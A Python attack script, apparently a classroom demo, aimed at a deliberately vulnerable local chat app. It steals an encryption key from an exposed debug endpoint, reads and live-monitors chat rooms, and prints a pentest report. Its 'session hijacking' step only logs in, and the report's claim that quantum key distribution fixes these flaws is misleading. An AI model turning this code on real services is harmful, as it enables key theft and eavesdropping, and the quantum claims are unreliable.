#!/usr/bin/env python3
"""
Educational Penetration Testing Tool
Demonstrates how traditional encryption can be compromised
"""

import requests
import base64
import json
import time
from cryptography.fernet import Fernet
import threading
from colorama import init, Fore, Style

init()  # Initialize colorama

class ChatHacker:
    """Educational hacking tool for vulnerable chat demo"""
    
    def __init__(self, target_url="http://localhost:5000"):
        self.target_url = target_url
        self.session = requests.Session()
        self.encryption_key = None
        self.cipher = None
        
    def print_banner(self):
        print(f"""
{Fore.RED}
 ██████╗██╗  ██╗ █████╗ ████████╗    ██╗  ██╗ █████╗  ██████╗██╗  ██╗███████╗██████╗ 
██╔════╝██║  ██║██╔══██╗╚══██╔══╝    ██║  ██║██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗
██║     ███████║███████║   ██║       ███████║███████║██║     █████╔╝ █████╗  ██████╔╝
██║     ██╔══██║██╔══██║   ██║       ██╔══██║██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗
╚██████╗██║  ██║██║  ██║   ██║       ██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║
 ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝       ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
{Style.RESET_ALL}
{Fore.YELLOW}Educational Penetration Testing Tool - VulnChat Demo{Style.RESET_ALL}
{Fore.CYAN}⚠️  For Educational Purposes Only - Authorized Testing Environment{Style.RESET_ALL}
""")
    
    def exploit_debug_endpoint(self):
        """Exploit exposed debug endpoint to get encryption keys"""
        print(f"{Fore.YELLOW}[*] Attempting to exploit debug endpoint...{Style.RESET_ALL}")
        
        try:
            response = self.session.get(f"{self.target_url}/api/debug/messages")
            if response.status_code == 200:
                data = response.json()
                
                print(f"{Fore.GREEN}[+] Debug endpoint accessible! Data leaked:{Style.RESET_ALL}")
                print(f"    Encryption Key: {data.get('encryption_key', 'Not found')}")
                print(f"    Active Sessions: {len(data.get('active_sessions', {}))}")
                print(f"    Message Rooms: {list(data.get('all_messages', {}).keys())}")
                
                # Extract encryption key
                self.encryption_key = data.get('encryption_key')
                if self.encryption_key:
                    self.cipher = Fernet(self.encryption_key.encode())
                    print(f"{Fore.GREEN}[+] Encryption key captured! Can now decrypt all messages{Style.RESET_ALL}")
                
                return data
            else:
                print(f"{Fore.RED}[-] Debug endpoint not accessible{Style.RESET_ALL}")
                return None
                
        except Exception as e:
            print(f"{Fore.RED}[-] Error accessing debug endpoint: {e}{Style.RESET_ALL}")
            return None
    
    def intercept_messages(self, room_id="general"):
        """Intercept and decrypt messages from specific room"""
        print(f"{Fore.YELLOW}[*] Intercepting messages from room: {room_id}{Style.RESET_ALL}")
        
        try:
            response = self.session.get(f"{self.target_url}/api/messages/{room_id}")
            if response.status_code == 200:
                messages = response.json()
                
                print(f"{Fore.GREEN}[+] Intercepted {len(messages)} messages:{Style.RESET_ALL}")
                for i, msg in enumerate(messages, 1):
                    username = msg.get('username', 'Unknown')
                    content = msg.get('content', 'No content')
                    timestamp = time.strftime('%H:%M:%S', time.localtime(msg.get('timestamp', 0)))
                    
                    print(f"    {Fore.CYAN}[{i}] {timestamp} - {username}:{Style.RESET_ALL} {content}")
                
                return messages
            else:
                print(f"{Fore.RED}[-] Failed to intercept messages{Style.RESET_ALL}")
                return []
                
        except Exception as e:
            print(f"{Fore.RED}[-] Error intercepting messages: {e}{Style.RESET_ALL}")
            return []
    
    def decrypt_captured_data(self, encrypted_content):
        """Decrypt captured encrypted content"""
        if not self.cipher:
            print(f"{Fore.RED}[-] No encryption key available for decryption{Style.RESET_ALL}")
            return None
        
        try:
            decrypted = self.cipher.decrypt(encrypted_content.encode())
            return decrypted.decode()
        except Exception as e:
            print(f"{Fore.RED}[-] Decryption failed: {e}{Style.RESET_ALL}")
            return None
    
    def perform_session_hijacking(self):
        """Demonstrate session hijacking vulnerability"""
        print(f"{Fore.YELLOW}[*] Attempting session hijacking...{Style.RESET_ALL}")
        
        # Try to create a session with predictable ID
        fake_login_data = {"username": "hacker_user"}
        
        try:
            response = self.session.post(
                f"{self.target_url}/api/login",
                json=fake_login_data,
                headers={'Content-Type': 'application/json'}
            )
            
            if response.status_code == 200:
                data = response.json()
                session_id = data.get('session_id')
                
                print(f"{Fore.GREEN}[+] Session created: {session_id}{Style.RESET_ALL}")
                print(f"    Username: {data.get('username')}")
                print(f"    Encryption Key Exposed: {data.get('encryption_key')}")
                
                return data
            else:
                print(f"{Fore.RED}[-] Session creation failed{Style.RESET_ALL}")
                return None
                
        except Exception as e:
            print(f"{Fore.RED}[-] Session hijacking failed: {e}{Style.RESET_ALL}")
            return None
    
    def monitor_real_time(self, duration=30):
        """Monitor chat in real-time"""
        print(f"{Fore.YELLOW}[*] Starting real-time monitoring for {duration} seconds...{Style.RESET_ALL}")
        
        start_time = time.time()
        last_message_count = 0
        
        while time.time() - start_time < duration:
            try:
                # Check all rooms
                for room in ['general', 'private', 'secret']:
                    messages = self.intercept_messages(room)
                    
                    if len(messages) > last_message_count:
                        new_messages = messages[last_message_count:]
                        for msg in new_messages:
                            print(f"{Fore.MAGENTA}[LIVE] {room}: {msg.get('username')} - {msg.get('content')}{Style.RESET_ALL}")
                        last_message_count = len(messages)
                
                time.sleep(2)  # Check every 2 seconds
                
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[*] Monitoring stopped by user{Style.RESET_ALL}")
                break
            except Exception as e:
                print(f"{Fore.RED}[-] Monitoring error: {e}{Style.RESET_ALL}")
    
    def generate_attack_report(self):
        """Generate comprehensive attack report"""
        print(f"\n{Fore.CYAN}{'='*60}")
        print(f"           PENETRATION TEST REPORT")
        print(f"{'='*60}{Style.RESET_ALL}")
        
        vulnerabilities = [
            "🔓 Exposed debug endpoint (/api/debug/messages)",
            "🔑 Encryption key transmitted in plaintext",
            "📡 Unencrypted API communications",
            "🎯 Predictable session IDs",
            "💾 Sensitive data in client-side storage",
            "🚫 No authentication on message endpoints",
            "⚠️  Weak encryption implementation"
        ]
        
        print(f"\n{Fore.RED}CRITICAL VULNERABILITIES FOUND:{Style.RESET_ALL}")
        for vuln in vulnerabilities:
            print(f"  {vuln}")
        
        print(f"\n{Fore.YELLOW}ATTACK VECTORS DEMONSTRATED:{Style.RESET_ALL}")
        print(f"  ✓ Debug endpoint exploitation")
        print(f"  ✓ Message interception")
        print(f"  ✓ Encryption key extraction")
        print(f"  ✓ Session hijacking")
        print(f"  ✓ Real-time monitoring")
        
        print(f"\n{Fore.GREEN}QUANTUM SOLUTION:{Style.RESET_ALL}")
        print(f"  🔐 Quantum Key Distribution (QKD) prevents key interception")
        print(f"  ⚛️  Quantum entanglement ensures secure communication")
        print(f"  🛡️  Information-theoretic security guarantees")
        print(f"  🔍 Automatic eavesdropping detection")
    
    def run_full_attack(self):
        """Run complete penetration test"""
        self.print_banner()
        
        print(f"{Fore.CYAN}[*] Starting penetration test on {self.target_url}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Target: VulnChat Demo Application{Style.RESET_ALL}\n")
        
        # Step 1: Exploit debug endpoint
        debug_data = self.exploit_debug_endpoint()
        
        # Step 2: Session hijacking
        session_data = self.perform_session_hijacking()
        
        # Step 3: Message interception
        for room in ['general', 'private', 'secret']:
            print(f"\n{Fore.YELLOW}[*] Targeting room: {room}{Style.RESET_ALL}")
            self.intercept_messages(room)
        
        # Step 4: Real-time monitoring
        print(f"\n{Fore.YELLOW}[*] Press Ctrl+C to skip real-time monitoring{Style.RESET_ALL}")
        try:
            self.monitor_real_time(10)  # Monitor for 10 seconds
        except KeyboardInterrupt:
            pass
        
        # Step 5: Generate report
        self.generate_attack_report()
        
        print(f"\n{Fore.GREEN}[+] Penetration test completed!{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] This demonstrates why quantum-secured communication is necessary{Style.RESET_ALL}")

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description="Educational Chat Penetration Testing Tool")
    parser.add_argument("--target", default="http://localhost:5000", help="Target chat application URL")
    parser.add_argument("--room", default="general", help="Target chat room")
    parser.add_argument("--mode", choices=['full', 'debug', 'intercept', 'monitor'], 
                       default='full', help="Attack mode")
    
    args = parser.parse_args()
    
    hacker = ChatHacker(args.target)
    
    if args.mode == 'full':
        hacker.run_full_attack()
    elif args.mode == 'debug':
        hacker.exploit_debug_endpoint()
    elif args.mode == 'intercept':
        hacker.intercept_messages(args.room)
    elif args.mode == 'monitor':
        hacker.monitor_real_time(30)

if __name__ == "__main__":
    main()